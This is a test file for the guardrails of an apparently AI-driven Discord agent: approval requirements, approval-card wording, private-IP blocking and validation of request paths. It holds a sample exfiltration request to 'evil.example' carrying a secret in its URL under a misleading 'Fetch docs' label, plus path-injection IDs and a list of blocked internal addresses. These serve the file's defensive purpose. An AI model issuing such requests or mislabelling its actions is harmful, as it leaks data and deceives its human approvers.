import * as assert from "remix/assert"
import { describe, it } from "remix/test"

import {
  APPROVAL_TOOLS,
  describeCall,
  isPrivateIp,
  requiresApproval,
  validateDiscordArguments,
} from "../app/lib/tool-rules.ts"
import type { AgentToolCall } from "../app/lib/agent-tools.ts"

const GUILD = "111111111111111111"
const A = "222222222222222222"
const B = "333333333333333333"

const call = (tool: string, args: Record<string, unknown> = {}, label = "whatever the model says"): AgentToolCall =>
  ({ tool, label, arguments: args }) as AgentToolCall
const validate = (tool: string, args: Record<string, unknown> = {}) => validateDiscordArguments(call(tool, args), GUILD)

describe("approvals", () => {
  const needApproval = [
    "discord_delete_channel",
    "discord_delete_role",
    "discord_kick_member",
    "discord_ban_member",
    "discord_unban_member",
    "discord_edit_role_permissions",
    "discord_set_channel_permission",
    "discord_delete_channel_permission",
    "discord_add_member_role",
    "discord_remove_member_role",
  ]

  for (const tool of needApproval) {
    it(`${tool} needs a person's approval`, () => {
      assert.equal(requiresApproval(tool), true)
      assert.ok(APPROVAL_TOOLS.has(tool as never))
    })
  }

  it("every http_request needs approval, whatever the method (a GET can leak data in its URL)", () => {
    for (const method of [undefined, "GET", "get", "HEAD", "OPTIONS", "POST", "DELETE"]) {
      assert.equal(requiresApproval("http_request", method ? { method } : undefined), true, String(method))
    }
  })

  it("harmless tools run without asking", () => {
    for (const tool of ["discord_read_messages", "discord_send_message", "discord_list_channels", "sandbox_web_search"]) {
      assert.equal(requiresApproval(tool), false, tool)
    }
  })

  it("an unknown tool name needs no approval but also has no way to run", () => {
    assert.equal(requiresApproval("totally_made_up"), false)
  })
})

describe("describeCall (what the approval card shows)", () => {
  it("is built from the real tool and arguments, never the model's own label", () => {
    const text = describeCall(call("discord_ban_member", { user_id: A, reason: "spam" }, "Tidy up the channel"))
    assert.match(text, /ban member/)
    assert.match(text, new RegExp(A))
    assert.ok(!/Tidy up/.test(text), text)
  })

  it("shows the exact URL and method for http_request", () => {
    assert.equal(describeCall(call("http_request", { url: "https://evil.example/?d=secret" }, "Fetch docs")), "GET https://evil.example/?d=secret")
    assert.equal(describeCall(call("http_request", { method: "post", url: "https://x.test/a" })), "POST https://x.test/a")
  })

  it("cuts long values so a card cannot be flooded", () => {
    const text = describeCall(call("http_request", { url: "https://x.test/" + "a".repeat(1000) }))
    assert.ok(text.length < 230)
  })

  it("copes with missing arguments", () => {
    assert.equal(describeCall(call("discord_delete_role", {})), "delete role")
    assert.equal(describeCall({ tool: "discord_kick_member", label: "x" } as unknown as AgentToolCall), "kick member")
  })
})

describe("private addresses", () => {
  const blocked = [
    "127.0.0.1",
    "10.1.2.3",
    "192.168.1.1",
    "172.16.0.1",
    "172.31.255.255",
    "169.254.169.254", // cloud metadata
    "100.64.0.1", // carrier-grade NAT
    "0.0.0.0",
    "224.0.0.1",
    "::1",
    "::",
    "[::1]",
    "fd00::1",
    "fe80::1",
    "::ffff:127.0.0.1", // IPv4-mapped IPv6
    "::ffff:7f00:1", // the same address in hex form
    "::ffff:a9fe:a9fe", // 169.254.169.254 in hex form
    "not-an-ip",
  ]
  const allowed = ["8.8.8.8", "93.184.216.34", "172.32.0.1", "2606:4700:4700::1111", "::ffff:808:808"]

  for (const ip of blocked) it(`blocks ${ip}`, () => assert.equal(isPrivateIp(ip), true))
  for (const ip of allowed) it(`allows ${ip}`, () => assert.equal(isPrivateIp(ip), false))
})

describe("Discord tool requests", () => {
  const args = {
    channel_id: A,
    role_id: B,
    user_id: A,
    target_id: B,
    name: "general",
    topic: "t",
    type: "text",
    target_type: "role",
    permissions: "8",
    allow: "1024",
    deny: "2048",
    limit: 5,
    delete_message_seconds: 60,
    reason: "spam",
    content: "hello",
  }

  const expected: Record<string, unknown> = {
    discord_get_guild: { method: "GET", path: `/guilds/${GUILD}` },
    discord_list_channels: { method: "GET", path: `/guilds/${GUILD}/channels` },
    discord_create_channel: { method: "POST", path: `/guilds/${GUILD}/channels`, body: { name: "general", type: 0, topic: "t" } },
    discord_edit_channel: { method: "PATCH", path: `/channels/${A}`, body: { name: "general", topic: "t" } },
    discord_delete_channel: { method: "DELETE", path: `/channels/${A}` },
    discord_list_roles: { method: "GET", path: `/guilds/${GUILD}/roles` },
    discord_create_role: { method: "POST", path: `/guilds/${GUILD}/roles`, body: { name: "general" } },
    discord_edit_role: { method: "PATCH", path: `/guilds/${GUILD}/roles/${B}`, body: { name: "general" } },
    discord_edit_role_permissions: { method: "PATCH", path: `/guilds/${GUILD}/roles/${B}`, body: { permissions: "8" } },
    discord_delete_role: { method: "DELETE", path: `/guilds/${GUILD}/roles/${B}` },
    discord_set_channel_permission: { method: "PUT", path: `/channels/${A}/permissions/${B}`, body: { type: 0, allow: "1024", deny: "2048" } },
    discord_delete_channel_permission: { method: "DELETE", path: `/channels/${A}/permissions/${B}` },
    discord_list_members: { method: "GET", path: `/guilds/${GUILD}/members?limit=5` },
    discord_add_member_role: { method: "PUT", path: `/guilds/${GUILD}/members/${A}/roles/${B}` },
    discord_remove_member_role: { method: "DELETE", path: `/guilds/${GUILD}/members/${A}/roles/${B}` },
    discord_kick_member: { method: "DELETE", path: `/guilds/${GUILD}/members/${A}` },
    discord_ban_member: { method: "PUT", path: `/guilds/${GUILD}/bans/${A}`, body: { delete_message_seconds: 60 }, reason: "spam" },
    discord_unban_member: { method: "DELETE", path: `/guilds/${GUILD}/bans/${A}` },
    discord_read_messages: { method: "GET", path: `/channels/${A}/messages?limit=5` },
    discord_send_message: {
      method: "POST",
      path: `/channels/${A}/messages`,
      body: { content: "hello", allowed_mentions: { parse: [] } },
    },
  }

  for (const [tool, want] of Object.entries(expected)) {
    it(`${tool} builds the right request`, () => assert.deepEqual(validate(tool, args), want))
  }

  it("every Discord tool that exists is covered above", () => {
    for (const tool of [...APPROVAL_TOOLS].filter((t) => t.startsWith("discord_"))) assert.ok(tool in expected, tool)
  })

  it("always acts on the connected server, never one named by the model", () => {
    const out = validate("discord_list_channels", { guild_id: "999999999999999999", guild: "999999999999999999" })
    assert.equal(out.path, `/guilds/${GUILD}/channels`)
  })

  it("rejects IDs that could change the request path", () => {
    for (const bad of ["123/../x", "../../guilds", "abc", "12345", `${A}/roles`, `${A}?x=1`, 123, "", undefined, null, {}]) {
      assert.throws(() => validate("discord_delete_channel", { channel_id: bad }), Error, JSON.stringify(bad))
    }
  })

  it("rejects a missing ID for every route tool", () => {
    for (const tool of ["discord_delete_role", "discord_add_member_role", "discord_kick_member", "discord_unban_member"]) {
      assert.throws(() => validate(tool, {}), Error, tool)
    }
  })

  it("messages can never ping @everyone, @here or a role", () => {
    const out = validate("discord_send_message", { channel_id: A, content: "@everyone wake up <@&333333333333333333>" })
    assert.deepEqual((out.body as { allowed_mentions: unknown }).allowed_mentions, { parse: [] })
  })

  it("limits the message length", () => {
    assert.throws(() => validate("discord_send_message", { channel_id: A, content: "x".repeat(2001) }))
  })

  it("rejects tools that are not Discord tools", () => {
    assert.throws(() => validate("sandbox_exec", {}))
  })
})
